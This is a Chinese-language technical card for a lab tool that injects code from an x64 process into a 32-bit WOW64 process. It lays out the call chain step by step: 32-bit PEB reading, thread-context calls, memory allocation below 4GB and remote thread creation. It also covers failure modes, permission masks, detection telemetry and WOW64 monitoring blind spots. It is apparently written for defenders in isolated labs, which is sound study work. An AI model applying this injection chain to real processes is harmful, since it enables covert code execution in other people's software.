# WOW64 跨架构注入（R-C2X-163）

语言/运行时：C++17（MSVC x64 注入方） ｜ 平台与架构：Windows 10/11 x64（AMD64）；目标为 WOW64（x86，`IMAGE_FILE_MACHINE_I386`）进程 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 17.x x64 工具集）；`NtQueryInformationProcess` 与 `NtCreateThreadEx` 从 `ntdll.dll` 运行时解析 ｜ 前提与权限：仅已授权隔离靶场或自有测试虚拟机内操作者自建的非关键 WOW64 测试进程；`OpenProcess` 完整模式需 `PROCESS_CREATE_THREAD|PROCESS_VM_OPERATION|PROCESS_VM_READ|PROCESS_VM_WRITE|PROCESS_QUERY_INFORMATION|PROCESS_QUERY_LIMITED_INFORMATION`（`0x143A`），只读检查模式需 `0x1410`（`VM_READ|QUERY_INFORMATION|QUERY_LIMITED_INFORMATION`）；上下文演示需 `OpenThread` 的 `THREAD_GET_CONTEXT|THREAD_SET_CONTEXT|THREAD_SUSPEND_RESUME`（`0x001A`）；目标非 WOW64 时 `Wow64GetThreadContext` 返回 `FALSE` 且 `GetLastError()==ERROR_INVALID_PARAMETER`（87） ｜ 动作：`IsWow64Process2` 判架构（`processMachine==IMAGE_FILE_MACHINE_I386` 且本进程为 x64 时走 WOW64 分支）→ `NtQueryInformationProcess(ProcessWow64Information=26)` 取 32 位 PEB → 64 位地址定位 `peb32+0x08`、4 字节读取 32 位 `ImageBaseAddress` → `Wow64GetThreadContext`/`Wow64SetThreadContext`（`WOW64_CONTEXT`，`ContextFlags=WOW64_CONTEXT_CONTROL`）读取并原值回写 `Eip/Esp` → `VirtualAllocEx`（WOW64 地址空间天然低于 4GB，另校验 `<0x100000000`）以 RW 分配并写入 32 位 shellcode 后改 RX → `CreateRemoteThread` 或 `NtCreateThreadEx` 以 32 位地址为起点创建 32 位线程；附高于 4GB 地址/64 位代码崩溃分支、32 位注入器经 `Sysnative` 或 64 位 helper 边界、`System32→SysWOW64` 与 `HKLM\Software→WOW6432Node` 视角换算、`Wow64DisableWow64FsRedirection` 只影响 WOW64 进程自身的核对 ｜ 占位符：`<TARGET_PID>`、`<TARGET_TID>`、`<SHELLCODE_X86_FILE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-163 的完整可编译 C++17 单文件实现，源文件保存为 `WOW64跨架构注入.cpp`（UTF-8 无 BOM）。它面向防守方与离线学习者，在隔离靶场中说明 **x64 注入器向 WOW64（32 位）目标进程做跨架构代码注入**的组成、运行条件、失败分支与检测观测。核心教学问题是：64 位注入器与 32 位目标之间存在指针宽度、PEB 布局、上下文结构、系统调用入口与文件/注册表重定向五层差异，为什么简单照搬 x64→x64 的 `VirtualAllocEx` + `WriteProcessMemory` + `CreateRemoteThread` 有时能跑、有时立刻让目标崩溃。

程序只在隔离测试虚拟机中对操作者亲手启动的自建测试进程工作，内置 PID 0/4/自身 PID 拒绝、`IsProcessCritical` 与关键系统进程映像名拒绝、`Toolhelp32` 线程归属 PID 核对，以及完整注入模式必须显式给出 `--lab-owned` 确认。程序不联网、不连接 C2、不做持久化、不绕过 PPL/CIG/ACG/CFG/EDR，也不内置真实攻击载荷。默认推荐的无害测试桩只有 5 字节：`31 C0 C2 04 00`（`xor eax, eax` 后 `ret 4`，按 x86 `stdcall` 约定把 `EAX` 置 0 并清掉 4 字节线程参数返回），线程正常退出码为 0。

程序提供三种互不混用的模式：

- **`--selftest`（离线自检，默认校验入口）**：只做四层配置合并、本地字节缓冲模拟 `PEB32+0x08` 4 字节读取、4GB 边界与 32 位截断算术、x64 机器码字节在 32 位下的错位解码长度推演、`WOW64_CONTEXT` 标志与 `Eip/Esp` 字段宽度核对、`System32↔SysWOW64` 与注册表键映射纯函数测试、`Sysnative` 路径字符串构造、MiniJson 解析测试，并在本 x64 进程调用线程上试调一次 `Wow64DisableWow64FsRedirection` 验证其返回 `FALSE`（若意外返回成功立即用 `Wow64RevertWow64FsRedirection` 恢复）。**不打开任何目标进程或线程、不分配远程内存、不写目标地址空间**。
- **`--inspect-only`（只读观测与上下文接口契约核对）**：以 `0x1410` 权限打开目标，调用 `IsWow64Process2`；若目标是 WOW64，读取 32 位 PEB 与 `ImageBaseAddress`、用 `TH32CS_SNAPMODULE|TH32CS_SNAPMODULE32` 统计模块视图中的 `SysWOW64` 模块数量，并对 `<TARGET_TID>` 短暂挂起后执行 `Wow64GetThreadContext` 读取 `Eip/Esp`、再调 `Wow64SetThreadContext` **原值回写同一组 `Eip/Esp`**（演示写上下文 API 的参数契约而不改变控制流），最后只调用一次 `ResumeThread` 退回原挂起计数。若目标是原生 x64（非 WOW64），不读 `peb32`，而是对 `<TARGET_TID>` 实际调用一次只读的 `Wow64GetThreadContext`，实测并记录它返回 `FALSE` 与 `ERROR_INVALID_PARAMETER`（87），随后按前提不符退出 3（`E_VERIFY`）。本模式不读取、不写入 shellcode 文件。
- **完整注入模式（默认动作模式，须显式加 `--lab-owned`）**：完整执行清单调用链——判架构为 WOW64 → 读 32 位 PEB 与 `ImageBaseAddress` → 对 `<TARGET_TID>` 做上述 `Eip/Esp` 读取与原值回写（验证 32 位上下文通路）→ 读取 `<SHELLCODE_X86_FILE>` → `VirtualAllocEx`（`PAGE_READWRITE`）并断言基址与末地址均低于 4GB → `WriteProcessMemory`（核对写入字节数）→ `VirtualProtectEx` 改为 `PAGE_EXECUTE_READ`（全程不留 RWX 窗口）并 `FlushInstructionCache` → 用 `CreateRemoteThread`（默认）或 `NtCreateThreadEx`（加 `--use-ntcreate`）以该 32 位地址为起点创建 32 位远程线程。成功后远程 RX 私有页保留不释放，程序最多等待 3000 ms 观察线程是否退出并报告退出码。

安全边界：所有示例只使用本机占位符、临时目录路径和自写无害测试字节，不写真实域名、公网 IP、令牌、凭据或密钥。`<TARGET_PID>` 与 `<TARGET_TID>` 必须属于同一台测试虚拟机内你自建的非保护（非 PPL）32 位测试进程。测试前对虚拟机打快照；测试后结束该自建靶进程或恢复快照以彻底回收远程页与异常转储。导入与检索本 Markdown 不会执行任何代码。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../项目文档/数据契约.md)「代码卡」；写法与详尽注释按 [写作规范](../../../../项目文档/写作规范.md)。检测映射链接库内 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[Windows 审计与 Sysmon 检测映射](../../../检测响应/检测工程与证据/Windows审计与Sysmon/检测映射.md) 与 [T1055 进程注入子技术对照](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)。

证据状态：**文档核对**。源码与检测说明依据微软官方 API 契约、Windows SDK 10.0.22621 头文件常量定义与库内检测资料静态撰写，**未在本机编译、未在靶场运行、未采集实机 Sysmon/ETW 事件**；涉及具体 Windows build 的 ETW 字段、Sysmon 配置过滤结果与 CET/EDR 拦截表现均属待靶场复测项。

### 调用链关键约定与易错点

1. **先用 `IsWow64Process2` 判架构，且只在本进程为 x64 时进入本卡分支**。`IsWow64Process2(hTarget, &processMachine, &nativeMachine)` 要求目标进程句柄具备 `PROCESS_QUERY_LIMITED_INFORMATION`（`0x1000`），需要 Windows 10 1703 及以上；本卡通过 `GetProcAddress(GetModuleHandleW(L"kernel32.dll"), "IsWow64Process2")` 运行时解析，避免在更旧系统上静态导入导致启动即失败。语义上：原生 x64 进程的 `processMachine` 为 `IMAGE_FILE_MACHINE_UNKNOWN`（`0`）、`nativeMachine` 为 `IMAGE_FILE_MACHINE_AMD64`（`0x8664`）；WOW64（x86）进程的 `processMachine` 为 `IMAGE_FILE_MACHINE_I386`（`0x014C`）、`nativeMachine` 为 `IMAGE_FILE_MACHINE_AMD64`。因此判据是 `processMachine == IMAGE_FILE_MACHINE_I386`，而不是 `processMachine != IMAGE_FILE_MACHINE_UNKNOWN`（后者还会把 ARM32 等其它模拟目标算进来）。本卡注入方必须是 x64：`static_assert(sizeof(void*) == 8)` 保证编译期位数，运行时再以 `IsWow64Process(GetCurrentProcess(), &selfWow64)` 确认自身不是 WOW64 进程。若目标是原生 x64，本卡拒绝进入注入分支（完整模式在分配内存前退出 3；`--inspect-only` 走 `Wow64GetThreadContext` 的 87 错误契约演示）。

2. **32 位 PEB：`ProcessWow64Information=26` 返回的变量宽度与 `peb32+0x08` 的 4 字节读取**。`NtQueryInformationProcess` 未在 `windows.h` 中声明，本卡从 `ntdll.dll` 解析原型。`ProcessWow64Information` 的信息类数值是 `26`（未公开枚举名，SDK `winternl.h` 未列出该枚举值，调用时以数值 `26` 传入并注释）。接收缓冲应声明为 `ULONG_PTR peb32 = 0;`（x64 调用方中 8 字节），`FourthBufferLength`/`ProcessInformationLength` 传 `sizeof(peb32)`（即 8），内核把目标 32 位 PEB 的用户态地址写进低 32 位，高位保持 0（与库内 mimikatz `kull_m_process.c` 取 `sizeof(PebBaseAddress)` 的做法一致）。返回值为 `NTSTATUS`，必须用 `st >= 0`（`NT_SUCCESS`）判断，不能按 Win32 `BOOL` 判断。拿到 `peb32` 后用 `ReadProcessMemory` 读取 `peb32 + 0x08`：`lpBaseAddress` 在 x64 调用方是 64 位指针（64 位地址定位），但 `nSize` **必须严格为 4 字节**（`sizeof(uint32_t)`），读入本地 `uint32_t imageBase32` 后再零扩展为 `uint64_t` 显示。偏移 `0x08` 来自 32 位 `PEB32` 布局：偏移 0–3 是 `InheritedAddressSpace`、`ReadImageFileExecOptions`、`BeingDebugged` 与位域字节，偏移 4–7 是 4 字节对齐填充，偏移 `0x08` 才是 4 字节宽的 `ImageBaseAddress`（偏移 `0x0C` 才是 `Ldr`）。x64 PEB 因为 `+0x08` 处先放 8 字节 `Mutant` 指针，`ImageBaseAddress` 在 `+0x10`；把 `+0x10` 套到 WOW64 目标上会读到 `Ldr`/`ProcessParameters` 区域指针，是常见错位 bug。

3. **`WOW64_CONTEXT`、`ContextFlags` 与 `Eip/Esp`；为什么非 WOW64 目标报 `ERROR_INVALID_PARAMETER`**。`WOW64_CONTEXT` 定义在 `winnt.h`，`WOW64_CONTEXT_CONTROL` 的值为 `0x00010001`（`WOW64_CONTEXT_i386 = 0x00010000` 与 `0x00000001` 的或值），覆盖 `SegCs`、`SegSs`、`Eflags`、`Eip`、`Esp` 等控制字段；注意 `Ebp`、`Eax`、`Ebx` 等通用整数寄存器属于 `WOW64_CONTEXT_INTEGER`（`0x00010002`），若只置 `WOW64_CONTEXT_CONTROL` 就去读 `Eax/Ebp` 会得到本地初始化值而非目标真实寄存器（与库内 [机制与源码拆解](../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md) 对 `transacted_hollowing` 混用 `CONTEXT_INTEGER` 的分析同源）。本卡按清单只用 `ContextFlags = WOW64_CONTEXT_CONTROL` 操作 `Eip` 与 `Esp`，二者均为 32 位 `DWORD`。调用前必须先 `SuspendThread`（返回原挂起计数，失败返回 `(DWORD)-1`），成功挂起几次就只能 `ResumeThread` 几次——本卡对每次挂起严格只调一次 `ResumeThread` 退回进入前状态，并用 RAII 守卫保证异常路径同样恢复。对非 WOW64（原生 x64）目标调用 `Wow64GetThreadContext` 会返回 `FALSE` 且 `GetLastError() == ERROR_INVALID_PARAMETER`（87），因为内核上下文接口要求目标线程处于 WOW64 环境；反方向对 WOW64 线程直接调原生 `GetThreadContext` 也常得到 87。`Wow64SetThreadContext` 在本卡中原值回写未改动的 `Eip/Esp`（拷贝自刚读出的结构体以保留合法段选择子），仅验证写权限与标志契约；若把 `Eip` 改成远程 shellcode 入口，则属于线程执行劫持（ATT&CK `T1055.003`，见同目录 [线程执行劫持](线程执行劫持.md)），不再是本卡的远程线程路径。另外，`OpenThread` 打开线程句柄本身不产生 Sysmon 10，`Sysmon 10` 来自配套的 `OpenProcess`。

4. **为什么 WOW64 目标里 `VirtualAllocEx` 天然低于 4GB，仍须显式校验**。WOW64 进程的用户态虚拟地址空间被限制在 32 位可寻址范围（`< 0x100000000`，默认用户态 2 GB，启用大地址感知的 32 位程序通常为 3 GB），内核分配器返回给 WOW64 进程的用户态地址天然落在低 4 GB。但 32 位指令指针 `Eip` 只有 32 位宽，无法表达任何 `≥ 0x100000000` 的地址，因此程序仍在分配后检查 `addr < 0x100000000ULL && size <= 0x100000000ULL - addr`；若不满足立即 `VirtualFreeEx` 并在写入 shellcode 前拒绝。分配保护用 `PAGE_READWRITE`（`0x04`），写入核对 `lpNumberOfBytesWritten` 等于载荷长度后再用 `VirtualProtectEx` 改为 `PAGE_EXECUTE_READ`（`0x20`），最后 `FlushInstructionCache`；全程不使用 `PAGE_EXECUTE_READWRITE`（RWX）。这类页是 `MEM_PRIVATE`（非 `MEM_IMAGE`），不会出现在 PEB 模块链表中，本身**不产生 Sysmon 7（ImageLoad）**，但会被非映像可执行私有页扫描发现。

5. **`CreateRemoteThread` 与 `NtCreateThreadEx` 如何为 WOW64 目标创建 32 位线程**。x64 调用方把远程基址强制转换为 `LPTHREAD_START_ROUTINE`（64 位函数指针类型），但其数值 `< 4 GB`。Windows 内核在创建线程时检查**目标进程**的机器类型（`ProcessWow64`）：目标是 WOW64 时，内核为其初始化 32 位用户态线程上下文（`Cs` 为 32 位代码段选择子 `0x23`、`Eip` 取起始地址低 32 位、`Esp` 指向低 4 GB 的新建 32 位栈），入口先经过 32 位 `SysWOW64\ntdll.dll` 的用户态线程启动包装再跳入起始地址。`CreateRemoteThread` 在 Win32 层最终也是调用 `ntdll!NtCreateThreadEx`；本卡支持两种入口便于对照用户态钩子覆盖差异：默认 `CreateRemoteThread(hTarget, nullptr, 0, start, nullptr, 0, &newTid)`，`--use-ntcreate` 则直接解析 `NtCreateThreadEx` 并以 `CreateFlags=0`、`ZeroBits/StackSize/MaximumStackSize=0`、`AttributeList=nullptr` 调用（`STATUS_ACCESS_DENIED` `0xC0000022` 映射为退出码 4 `E_PERM`）。两者跨进程创建新线程都会进入内核线程创建通知回调，通常都会产生 Sysmon 8。

6. **失败分支 A：把 64 位 shellcode 或高于 4GB 的地址写入 WOW64 目标会执行崩溃**。分两类物理原因：
   - **地址截断**：若远程入口地址 `≥ 0x100000000`（例如在原生 x64 地址空间高半部手工写入页、或从 32 位上下文硬塞 64 位指针值），32 位线程 `Eip` 只能装入低 32 位，实际跳转到被截断后的地址（例如 `0x1001234000` 变成 `0x01234000`）。该地址多半未映射或属于无关数据页，取指即触发 `STATUS_ACCESS_VIOLATION`（`0xC0000005`）。
   - **指令集宽度错位**：x64 机器码中的 REX 前缀字节 `0x48`–`0x4F` 在 32 位模式下**不是 REX 前缀**，而是单字节 `dec eax`–`dec edi` / `inc` 指令。以常见的 `48 B8 <8 字节 imm64>`（`movabs rax, imm64`，x64 长 10 字节）为例，32 位解码先执行 1 字节 `dec eax`，再把 `0xB8` 当 `mov eax, imm32` 吃掉随后 4 字节立即数，剩下 4 字节立即数被当成独立指令流继续执行，整条指令边界完全错位；随后遇到 64 位专用系统调用序列（如 `syscall` `0F 05`）或任意数据字节可能触发 `STATUS_ILLEGAL_INSTRUCTION`（`0xC000001D`）或非法内存访问。32 位 `ret`（`0xC3`）只弹 4 字节返回地址，若载荷不清理线程参数或不以线程过程约定返回（本卡测试桩用 `ret 4`），返回包装栈也可能错乱。
   - **可观测结果**：未处理异常经 32 位 `SysWOW64\ntdll.dll` 异常分发进入 WER，目标进程可能整体终止（不只是新线程退出），产生应用程序错误日志（事件 ID 1000）与 Windows Error Reporting（事件 ID 1001）或 `.wer`/转储文件；Sysmon 本身没有专门的「远程注入导致崩溃」事件。本程序正常流程**主动阻断**高于 4GB 的地址并不把远程页在执行后释放，但无法在静态上可靠区分一份非 `MZ` 裸字节文件是 32 位还是 64 位机器码——若用户误把 64 位裸 shellcode 放进 `<SHELLCODE_X86_FILE>`，注入动作本身会完成，随后线程在观察窗口内以 `0xC0000005`/`0xC000001D` 等异常码退出，程序将其判为 `E_VERIFY`（退出码 3）并保留远程页供复盘。`--selftest` 在本地纯算术/字节表层面复现截断与指令长度错位，不真的让任何进程崩溃。

7. **失败分支 B：32 位注入器对 64 位目标不可行，需 `Sysnative` 或 64 位 helper/代理**。本卡假设注入方是 x64（x64→WOW64 是内核原生支持的跨架构方向）。反过来，**32 位注入器运行在 WOW64 下**，自身只有 32 位地址空间与 32 位 `ntdll.dll`，无法为原生 64 位目标构造 64 位 `CONTEXT`、传递高于 4GB 的入口/参数指针，也不能正确初始化 64 位线程入口上下文；32 位进程对 64 位目标调用 `CreateRemoteThread` 不可行（常返回 `ERROR_INVALID_PARAMETER` 等失败）。可行路径是使用 **64 位 helper 或 64 位代理**：由 64 位进程执行 `OpenProcess`/`VirtualAllocEx`/写内存/建线程，32 位端只通过本地 IPC 或命令行把目标 PID 与载荷文件路径交给它。32 位进程在命令行里启动系统自带的 64 位程序时，若直接写 `C:\Windows\System32\...` 会被 WOW64 重定向到 `SysWOW64`（那里是 32 位版本或根本不存在），须改用虚拟路径前缀 `%SystemRoot%\Sysnative\`（如 `%SystemRoot%\Sysnative\cmd.exe` 或位于 `System32` 的 64 位系统工具）访问真实 64 位 `System32` 目录。注意 `Sysnative` 只是 **WOW64 进程文件系统重定向器识别的虚拟别名，磁盘上并不存在该目录**：在 x64 进程、64 位资源管理器里访问 `Sysnative` 会报路径不存在；而位于非 `System32` 目录（例如 `C:\lab\tools\helper64.exe`）的自编译 64 位 helper 不受 `System32` 重定向影响，32 位进程直接按原路径启动即可。本卡代码只提供纯字符串构造函数与自检断言，不自动拉起任何外部 helper 进程。

8. **文件系统与注册表重定向：`System32→SysWOW64`、`HKLM\Software→WOW6432Node`，以及 `Wow64DisableWow64FsRedirection` 的真实边界**。WOW64 目标自己访问 `C:\Windows\System32\foo.dll` 时，32 位系统库路径转换会把它重定向到 `C:\Windows\SysWOW64\foo.dll`（32 位 DLL）；因此若后续步骤让目标自己按路径加载模块，写入目标的路径必须按目标视角换算成 32 位 DLL 路径（直接把 64 位 `System32` DLL 交给 32 位 `LoadLibrary` 会报 `ERROR_BAD_EXE_FORMAT` 193，或触发路径重定向后拿到 32 位版本）。注册表方面，WOW64 目标读取 `HKLM\Software\...` 默认落到 32 位视图 `HKLM\Software\WOW6432Node\...`（`HKLM\Software` 本身与 `WOW6432Node` 下已带该段的路径不能重复叠加；`Classes` 等共享/反射键与 `KEY_WOW64_64KEY`/`KEY_WOW64_32KEY` 显式访问标志另有规则，`HKCU\Software` 常规键不做 `WOW6432Node` 映射）。x64 注入器自身**不受** WOW64 文件系统重定向影响（它的 `System32` 就是 64 位 `System32`），所以「注入器在本机看到的文件」与「目标进程打开同一路径拿到的文件」可能不是同一个文件；本卡用纯函数 `mapSystem32ForWow64Target` 和 `mapRegistryForWow64Target` 演示把逻辑路径/键换算为目标视角。另外，`Wow64DisableWow64FsRedirection` **只在 WOW64 进程内部有效，且只影响调用它的那一条线程的文件系统重定向状态（per-thread）**：它不能从外部改变目标进程的重定向设置，不影响注册表重定向，在原生 x64 进程中调用会返回 `FALSE`（程序记录实际 `GetLastError()` 并在自检中验证返回失败）；微软官方也建议优先使用 `Sysnative` 路径别名，而不是围绕普通 Win32 调用成对调用 Disable/Revert（句柄/路径缓存可能混用两个视图）。

9. **权限掩码、最小权限与保护边界**。完整模式 `OpenProcess` 申请 `0x143A`：`PROCESS_CREATE_THREAD`（`0x0002`）+ `PROCESS_VM_OPERATION`（`0x0008`）+ `PROCESS_VM_READ`（`0x0010`，读 `ImageBaseAddress` 必需）+ `PROCESS_VM_WRITE`（`0x0020`）+ `PROCESS_QUERY_INFORMATION`（`0x0400`）+ `PROCESS_QUERY_LIMITED_INFORMATION`（`0x1000`）；`--inspect-only` 不建远程线程、不写内存，申请 `0x1410`（去掉 `0x2`/`0x8`/`0x20`）。上下文阶段 `OpenThread` 申请 `0x001A`（`GET_CONTEXT 0x8 | SET_CONTEXT 0x10 | SUSPEND_RESUME 0x2`），非 WOW64 错误探针只申请 `THREAD_GET_CONTEXT`（`0x0008`）。PPL 进程、跨完整性级别或缺少 `SeDebugPrivilege` 时 `OpenProcess` 可能返回 `ERROR_ACCESS_DENIED`（5），本卡统一映射退出码 4（`E_PERM`）且不尝试绕过。

10. **遥测覆盖边界与 WOW64 上下文盲区**。跨进程写内存与建线程的主要系统遥测是 Sysmon 10/8 与 ETW-TI（`Microsoft-Windows-Threat-Intelligence`）的 `NtAllocateVirtualMemory`/`NtWriteVirtualMemory`/`NtProtectVirtualMemory`/`NtSetContextThread`/`NtCreateThreadEx` 事件；ETW-TI 是受保护 provider，普通用户态 ETW 会话无法直接订阅，通常需要 AM-PPL 安全产品或内核驱动。库内 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 第 7 条明确指出：WOW64 目标走 `Wow64GetThreadContext`/`Wow64SetThreadContext` 路径时，许多只解析原生 64 位 `CONTEXT`（只看 `Rip`）的采集器会漏掉 `Eip` 变化或只记录原生字段，防守侧必须显式按 WOW64 目标分支采集/解析 32 位上下文。同理，64 位 `EnumProcessModules` 默认只看 64 位模块视图；用 Toolhelp 观察 WOW64 目标模块时要带 `TH32CS_SNAPMODULE32`，否则容易把 32 位模块漏掉。

## 配置、占位符与日志

只列本卡用到的占位符。`<TARGET_PID>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` 在 D02 第 2 节固定表中；`<TARGET_TID>` 与 `<SHELLCODE_X86_FILE>` 由交接需求行指定，按 D02 第 2.1 节命名规则（JSON 字段小写下划线、环境变量 `CSKF_<NAME>`、编译宏 `CSKF_<NAME>_DEFAULT`）在本卡内声明，跨卡复用前须先登记到 D02 第 2 节并同步 D18 术语表（**写卡时回填**）。`<SHELLCODE_X86_FILE>` 沿用 D02 `<SHELLCODE_FILE>` 的类型与约束，但默认值改为 `shellcode_x86.bin` 以区分位数。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，D02 默认 `1234`（仅示意）；十进制正整数，避开 PID 0/4 与自身 PID | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT`（数字宏，不加引号） | `--target-pid` | 自建 WOW64 靶进程 PID；非自检模式必须由命令行/环境变量/JSON 显式提供（不能只靠默认示意值） |
| `<TARGET_TID>` | uint32，卡级默认 `4321`（仅示意，D02 第 2 节写卡时回填）；十进制正整数 | `target_tid` | `CSKF_TARGET_TID` | `CSKF_TARGET_TID_DEFAULT`（数字宏，不加引号） | `--target-tid` | 目标进程内用于 `Eip/Esp` 上下文演示的既有线程 ID；须显式提供，且经 `Toolhelp32` 核对属于 `<TARGET_PID>`，不能是本程序当前线程 |
| `<SHELLCODE_X86_FILE>` | path，卡级默认 `./payload/shellcode_x86.bin`（D02 第 2.4 节写卡时回填）；1 B–16 MiB，路径 ≤260 字符 | `shellcode_x86_file` | `CSKF_SHELLCODE_X86_FILE` | `CSKF_SHELLCODE_X86_FILE_DEFAULT`（字符串宏，带引号） | `--shellcode-x86-file` | 自备 32 位位置无关测试载荷原始字节文件；不得以 `MZ` 开头，不提交二进制；完整模式读取，`--selftest`/`--inspect-only` 不读取 |
| `<CONFIG_FILE>` | path，D02 默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT`（字符串宏） | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层为对象、拒绝重复键与尾随内容 |
| `<LOG_LEVEL>` | enum，D02 默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT`（字符串宏） | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别的日志不输出 |

本卡自有命令行选项（不是 D02 占位符，不写入 JSON）：`--selftest`（离线纯内存自检）、`--inspect-only`（只读观测 + 上下文原值回写/非 WOW64 错误探针）、`--lab-owned`（完整注入必需的靶场归属确认）、`--use-ntcreate`（远程线程创建改用 `NtCreateThreadEx` 而非 `CreateRemoteThread`）、`--help`（打印用法并退出 0）。`--selftest` 与 `--inspect-only` 互斥；非自检模式必须显式提供 `target_pid` 与 `target_tid`；完整模式还必须加 `--lab-owned`。

四层合并顺序为 `命令行 > CSKF_* 环境变量（非空才生效）> JSON 字段 > 编译期默认宏`。错误分类：未知命令行参数、缺值/空值、`log_level` 非枚举、`shellcode_x86_file` 为空或超 260 字符、非自检模式未显式给出 `target_pid`/`target_tid`、PID/TID 为 0 或 PID≤4/自身 PID、完整模式缺 `--lab-owned`、命令行数字越界/非十进制、JSON 数字字段为负数/小数/指数或超 uint32 范围、载荷文件大小不在 1 B–16 MiB 或以 `MZ` 开头、显式配置文件不存在均退出 1（`E_ARG`；找不到 PID/文件用 `E_NOT_FOUND` 同为退出码 1）；JSON 语法错误、BOM、非 UTF-8、重复键、空文件、超 1 MiB、顶层非对象退出 3（`E_JSON`）；JSON 字段类型不符（如 `target_pid` 写成字符串、`log_level` 写成数字）或环境变量数字解析失败退出 3（`E_VERIFY`）；配置文件读取权限被拒退出 4（`E_PERM`）。

隔离靶场 `cskf.json` 示例（只含本卡用到的 4 个 JSON 字段，合法 JSON，可用 `jq -e . cskf.json >/dev/null` 校验；不含真实令牌、凭据与主机信息）：

```json
{
  "target_pid": 1234,
  "target_tid": 4321,
  "shellcode_x86_file": "./payload/shellcode_x86.bin",
  "log_level": "INFO"
}
```
条件：仅在已授权隔离靶场临时目录使用；运行前把 `1234`、`4321` 换成自建 WOW64 测试进程与其非关键线程的 PID/TID（PowerShell 可用 `Get-Process -Id <PID>` 与 `(Get-Process -Id <PID>).Threads` 核对），测试后删除本文件，不提交入库。
检测/噪声：读取配置只在注入器本机产生普通文件读取（不产生 Sysmon 11 文件创建事件，也不产生跨进程访问）；`config.loaded` 只记合并后的 PID/TID/路径/日志级别摘要，不打印 JSON 原文；未知 JSON 字段只记一次 WARN 计数，不打印字段名或字段值。

自写 5 字节无害 32 位测试桩文件可在隔离虚拟机 PowerShell 中生成（仅写本机当前目录，不上传、不入库）：

`New-Item -ItemType Directory -Force .\payload | Out-Null; [IO.File]::WriteAllBytes((Join-Path $PWD 'payload\shellcode_x86.bin'), [byte[]](0x31,0xC0,0xC2,0x04,0x00))`

该桩字节为 `xor eax, eax`（`31 C0`）+ `ret 4`（`C2 04 00`），执行后 `EAX=0` 并按 `stdcall` 弹出 4 字节参数返回内核 32 位线程启动包装，线程退出码为 `0`。

日志按 D02 第 4 节写 `stderr`，每行一个 UTF-8 无 BOM JSON 对象（不新增扩展字段）：固定字段 `ts`（RFC 3339 UTC 毫秒时间戳带 `Z`）、`level`、`component`（固定 `wow64inj`）、`event`、`session_id`（恒 `""`）、`task_id`（恒 `""`）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选字段仅用 `err`（`短码: 原因`）、`bytes`（实际读写的载荷字节数）与 `duration_ms`。事件名：`config.loaded`、`config.default_missing`（WARN）、`config.unknown_field`（WARN）、`selftest.begin`、`selftest.fs_redir_probe`、`selftest.ok`、`payload.loaded`、`process.opened`、`arch.checked`、`arch.non_wow64`（WARN）、`peb32.read`、`modules.observed`、`context.wow64_read`（INFO，另有一条挂起提示为 DEBUG）、`context.wow64_writeback`、`context.non_wow64_error`、`alloc.low4gb`、`memory.written`、`protect.rx`、`thread.created`、`thread.exited`、`thread.faulted`（WARN）、`thread.wait_timeout`（WARN）、`inspect.ok`、`inject.ok`、`rollback.forced`（WARN，仅守卫恢复挂起计数失败时）、`fatal`（ERROR）。

以下 JSONL 为虚构示意日志（时间戳、PID、TID 与地址均为教学示例值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.100Z","level":"INFO","component":"wow64inj","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: pid=51234 tid=51300 mode=inject log_level=INFO json_loaded=1"}
{"ts":"2026-12-23T08:00:00.104Z","level":"INFO","component":"wow64inj","event":"arch.checked","session_id":"","task_id":"","rc":0,"msg":"wow64 target confirmed: processMachine=0x14c nativeMachine=0x8664 local_x64=1"}
{"ts":"2026-12-23T08:00:00.108Z","level":"INFO","component":"wow64inj","event":"peb32.read","session_id":"","task_id":"","rc":0,"msg":"peb32=0x0037f000 image_base32=0x00aa0000 offset=0x08 read_bytes=4"}
{"ts":"2026-12-23T08:00:00.112Z","level":"INFO","component":"wow64inj","event":"context.wow64_writeback","session_id":"","task_id":"","rc":0,"msg":"Wow64SetThreadContext roundtrip ok: eip=0x76b21040 esp=0x00e8f9b0 unchanged=1"}
{"ts":"2026-12-23T08:00:00.118Z","level":"INFO","component":"wow64inj","event":"alloc.low4gb","session_id":"","task_id":"","rc":0,"msg":"remote RW buffer below 4GB verified","bytes":5}
{"ts":"2026-12-23T08:00:00.120Z","level":"INFO","component":"wow64inj","event":"thread.created","session_id":"","task_id":"","rc":0,"msg":"32-bit remote thread created via CreateRemoteThread start=0x01f40000 below_4gb=1"}
{"ts":"2026-12-23T08:00:00.124Z","level":"INFO","component":"wow64inj","event":"thread.exited","session_id":"","task_id":"","rc":0,"msg":"remote thread exited with code=0 exit_code=0x0 remote_page_kept=1"}
{"ts":"2026-12-23T08:00:00.125Z","level":"INFO","component":"wow64inj","event":"inject.ok","session_id":"","task_id":"","rc":0,"msg":"wow64 cross-arch injection chain completed; terminate lab process to reclaim page","duration_ms":25}
```
